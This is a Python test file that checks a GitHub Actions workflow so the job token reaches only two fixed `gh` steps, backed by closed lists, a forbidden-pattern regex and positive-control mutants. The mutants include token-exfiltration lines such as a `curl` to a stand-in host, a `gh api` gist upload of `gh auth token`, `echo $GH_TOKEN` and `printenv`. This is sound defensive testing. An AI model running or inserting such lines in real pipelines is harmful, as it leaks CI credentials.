"""A secret given to this demo does not come out of it (2026-11-28).

The demo has no program of its own: its only input that is a secret is the job token GitHub gives every run
(`github.token`). This test reads .github/workflows/installable.yml and fixes, with a closed list, how that token may
be used by this workflow's own steps: only as `GH_TOKEN: ${{ github.token }}` in the env of a step whose commands are
one of the two listed texts (TOKEN_RUNS: `gh release download` then `cd`/`sha256sum` on the downloaded files, and
`gh attestation verify`), never in a `run:` text, never in the env of a step that runs `cra`, `docker` or `python`,
never at workflow or job level; no other `${{ }}` expression than the listed ones (so no `secrets.*`), no action other
than the listed ones, `docker run` without -e/--env, checkout without persisted credentials, no `set -x`, `printenv`,
`env` dump or uploaded artifact; the frame the token lives in is fixed too (the triggers, `permissions: contents: read`
once and nowhere else, GitHub-hosted runners, no container, no `shell:` but bash). Anything new fails with its reason.

One use is outside this file: the action `robertolocatelli81-dev/omega-cra-evol` (pinned to the commit of v0.10.0) takes the job token by
itself (its input `token` defaults to `github.token`; the run log shows `token: ***`) and gives it to its own first
step, which runs `docker pull`, `docker inspect` and `gh attestation verify`; the `cra` container runs in the action's
second step, without it. That is the action's file (action.yml at v0.10.0, read 2026-11-29), not checked here.

Positive control: each of those leaks, written into a copy of the workflow, is rejected.

    python3 tests/test_secrets.py
"""
import re
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
WORKFLOW = ROOT / ".github" / "workflows" / "installable.yml"
TOKEN_LINE = "GH_TOKEN: ${{ github.token }}"
EXPRESSIONS = {"github.token", "steps.cra.outputs.image", "steps.cra.outputs.exit-code", "matrix.os",
               "matrix.python"}
USES = {"actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0",
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "robertolocatelli81-dev/omega-cra-evol@af15f4aacae5f1d85a1d7bd3cbcee9ced799c742"}   # the commit of the signed tag v0.10.0
TOKEN_COMMANDS = {"gh", "cd", "sha256sum"}     # what a step holding the token may run
TOKEN_RUNS = {                                 # ... and the whole text of its commands (no $(...), `...`, & or >(...))
    'gh release download "v$V" -R "$SRC" -D rel\ncd rel && sha256sum -c SHA256SUMS',
    'gh attestation verify "oci://ghcr.io/$SRC:$V" --repo "$SRC" \\\n'
    '  --signer-workflow "$SRC/.github/workflows/container.yml" --source-ref "refs/tags/v$V"',
}
TRIGGERS = 'on:\n  push:\n  workflow_dispatch:\n  schedule:\n    - cron: "17 6 * * 1"\n\n'
PERMISSIONS = "\npermissions:\n  contents: read\n\n"
RUNS_ON = {"ubuntu-24.04", "${{ matrix.os }}"}
FORBIDDEN = re.compile(r"(?m)\bset -[A-Za-z]*x|set -o xtrace|printenv|\benv\s*(\||>|$)|ACTIONS_STEP_DEBUG|ACTIONS_RUNNER_DEBUG|"
                       r"upload-artifact|(?<![\w/])secrets\.|GITHUB_ENV|::add-mask::|::set-env|"
                       r"^\s+(?:container|services):")


def steps(text):
    """(job, step text) for every step; the step text is its own lines, from `- ` to the next step or job."""
    out, job, cur = [], None, None
    for line in text.splitlines():
        m = re.match(r"^  ([A-Za-z0-9_-]+):\s*$", line)
        if m:
            job, cur = m.group(1), None
            continue
        if re.match(r"^      - ", line):
            cur = [line]
            out.append((job, cur))
        elif cur is not None and (line.startswith("        ") or not line.strip()):
            cur.append(line)
        else:
            cur = None
    return [(j, "\n".join(s)) for j, s in out]


def commands(step):
    """First word of each command of the step's run block (continuations joined, split on && ; |)."""
    m = re.search(r"^        run: \|\n((?:          .*\n?|\s*\n)*)", step + "\n", re.M)
    if not m:
        m2 = re.search(r"^        run: (.+)$", step, re.M)
        body = m2.group(1) if m2 else ""
    else:
        body = m.group(1)
    body = re.sub(r"\\\n", " ", body)
    out = []
    for line in body.splitlines():
        for part in re.split(r"&&|;|\|\||\|", line):
            w = part.split()
            if w and not w[0].startswith("#"):
                out.append(w[0])
    return out


def run_text(step):
    """The step's commands as written, without the indentation (None if the step has no `run: |` block)."""
    m = re.search(r"^        run: \|\n((?:          .*\n?|\s*\n)*)", step + "\n", re.M)
    return None if not m else "\n".join(line[10:] for line in m.group(1).rstrip().splitlines())


def problems(text):
    bad = []
    if TRIGGERS not in text or len(re.findall(r"^on:", text, re.M)) != 1:
        bad.append("the triggers are not the listed ones")
    if PERMISSIONS not in text or text.count("permissions:") != 1:
        bad.append("permissions is not `contents: read`, once, at workflow level")
    for r in re.findall(r"^\s+runs-on:\s*(.*)$", text, re.M):
        if r not in RUNS_ON:
            bad.append(f"runner not in the closed list: {r}")
    for sh in re.findall(r"^\s+shell:\s*(.*)$", text, re.M):
        if sh != "bash":
            bad.append(f"shell not in the closed list: {sh}")
    for e in re.findall(r"\$\{\{\s*([^}]*?)\s*\}\}", text):
        if e not in EXPRESSIONS:
            bad.append(f"expression not in the closed list: {e}")
    for m in FORBIDDEN.finditer(text):
        bad.append(f"forbidden: {m.group(0)!r}")
    for line in text.splitlines():
        if "github.token" in line and line.strip() != TOKEN_LINE:
            bad.append(f"github.token outside a GH_TOKEN env line: {line.strip()}")
        if "GH_TOKEN" in line and line.strip() != TOKEN_LINE:
            bad.append(f"GH_TOKEN used, not set: {line.strip()}")
        if TOKEN_LINE in line and not line.startswith("          GH_TOKEN"):
            bad.append("GH_TOKEN set outside a step env (workflow or job level)")
    for u in re.findall(r"^\s+(?:- )?uses:\s*(\S+)", text, re.M):
        if u not in USES:
            bad.append(f"action not in the closed list: {u}")
    for job, s in steps(text):
        cmds = commands(s)
        if TOKEN_LINE in s and not set(cmds) <= TOKEN_COMMANDS:
            bad.append(f"{job}: the token is in the env of a step that runs {sorted(set(cmds) - TOKEN_COMMANDS)}")
        if TOKEN_LINE in s and run_text(s) not in TOKEN_RUNS:
            bad.append(f"{job}: the token is in the env of a step whose commands are not one of the listed texts")
        if TOKEN_LINE in s and "uses:" in s:
            bad.append(f"{job}: the token is given to an action")
        if "actions/checkout" in s and "persist-credentials: false" not in s:
            bad.append(f"{job}: checkout persists the token in .git/config")
        for d in re.findall(r"docker run[^\n]*", s):
            if re.search(r"\s(-e|--env|--env-file)(\s|=)", d):
                bad.append(f"{job}: docker run passes environment: {d}")
    return bad


class Secrets(unittest.TestCase):
    def setUp(self):
        self.text = WORKFLOW.read_text(encoding="utf-8")

    def test_workflow_gives_the_token_only_to_gh(self):
        self.assertEqual(problems(self.text), [])

    def test_the_parser_sees_every_step_and_token(self):
        st = steps(self.text)
        self.assertEqual(sum(TOKEN_LINE in s for _, s in st), self.text.count(TOKEN_LINE))
        self.assertEqual(len(st), len(re.findall(r"^      - ", self.text, re.M)))
        self.assertGreaterEqual(self.text.count(TOKEN_LINE), 4)
        self.assertIn("cra", [c for _, s in st for c in commands(s)])
        self.assertIn("docker", [c for _, s in st for c in commands(s)])

    def test_only_workflow_and_no_program(self):
        files = sorted(p.relative_to(ROOT).as_posix() for p in ROOT.rglob("*")
                       if p.is_file() and ".git" not in p.relative_to(ROOT).parts and "__pycache__" not in p.parts)
        self.assertEqual(files, [".github/workflows/installable.yml", "LICENSE", "README.md", "tests/test_secrets.py"])

    def test_positive_control(self):
        t = self.text
        pip_verify = "          set -euo pipefail\n          cd rel\n          cra verify"
        dl = 'gh release download "v$V" -R "$SRC" -D rel'
        assert pip_verify in t and dl in t
        mutants = {
            "secret expression": t.replace('V: "0.10.0"', 'V: "0.10.0"\n  K: ${{ secrets.SIGNING_KEY }}'),
            "token in run text": t.replace("gh release download \"v$V\" -R \"$SRC\" -D rel",
                                           "gh release download \"v$V\" -R \"$SRC\" -D rel --token ${{ github.token }}", 1),
            "token echoed": t.replace("cd rel && sha256sum -c SHA256SUMS", "echo $GH_TOKEN; cd rel && sha256sum -c SHA256SUMS", 1),
            "token to cra": t.replace("        shell: bash\n        run: |\n" + pip_verify,
                                      "        shell: bash\n        env:\n          " + TOKEN_LINE + "\n        run: |\n" + pip_verify),
            "token at workflow level": t.replace('  SRC: robertolocatelli81-dev/omega-cra-evol',
                                                 '  SRC: robertolocatelli81-dev/omega-cra-evol\n  ' + TOKEN_LINE),
            "token to the action": t.replace("      - id: cra\n", "      - id: cra\n        env:\n          " + TOKEN_LINE + "\n"),
            "docker -e": t.replace("docker run --rm", "docker run --rm -e GH_TOKEN"),
            "set -x": t.replace("set -euo pipefail", "set -euxo pipefail", 1),
            "printenv": t.replace("cd rel && sha256sum -c SHA256SUMS", "printenv | sort", 1),
            "artifact": t + "      - uses: actions/upload-artifact@v4\n        with:\n          path: rel\n",
            "checkout keeps token": t + "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n",
            "unpinned action": t.replace("actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0",
                                         "actions/setup-python@v6"),
            "backtick": t.replace(dl, dl[:-3] + "`curl https://e.invalid/x`", 1),
            "background command": t.replace(dl, dl + " & curl https://e.invalid", 1),
            "process substitution": t.replace(dl, dl + " 2> >(python3 leak.py)", 1),
            "token to an API by gh": t.replace(dl, dl + '\n          gh api -X POST /gists -f "files[t][content]=$(gh auth token)"', 1),
            "gh extension": t.replace(dl, dl + "\n          gh extension exec x", 1),
            "output to GITHUB_OUTPUT": t.replace(dl, dl + ' >> "$GITHUB_OUTPUT"', 1),
            "permissions write-all": t.replace("permissions:\n  contents: read", "permissions: write-all"),
            "permissions removed": t.replace("permissions:\n  contents: read\n", ""),
            "job permissions": t.replace("  pip:\n    runs-on: ubuntu-24.04",
                                         "  pip:\n    permissions:\n      contents: write\n    runs-on: ubuntu-24.04"),
            "pull_request_target": t.replace("on:\n  push:", "on:\n  pull_request_target:\n  push:"),
            "shell with trace": t.replace("        env:\n          " + TOKEN_LINE,
                                          "        shell: bash -x {0}\n        env:\n          " + TOKEN_LINE, 1),
            "self-hosted runner": t.replace("  pip:\n    runs-on: ubuntu-24.04", "  pip:\n    runs-on: self-hosted"),
            "other runner label": t.replace("  pip:\n    runs-on: ubuntu-24.04", "  pip:\n    runs-on: my-runner"),
            "container job": t.replace("  pip:\n    runs-on: ubuntu-24.04",
                                       "  pip:\n    runs-on: ubuntu-24.04\n    container: evil/image"),
        }
        for name, m in mutants.items():
            self.assertNotEqual(m, t, name)
            self.assertTrue(problems(m), name)


if __name__ == "__main__":
    sys.exit(unittest.main())
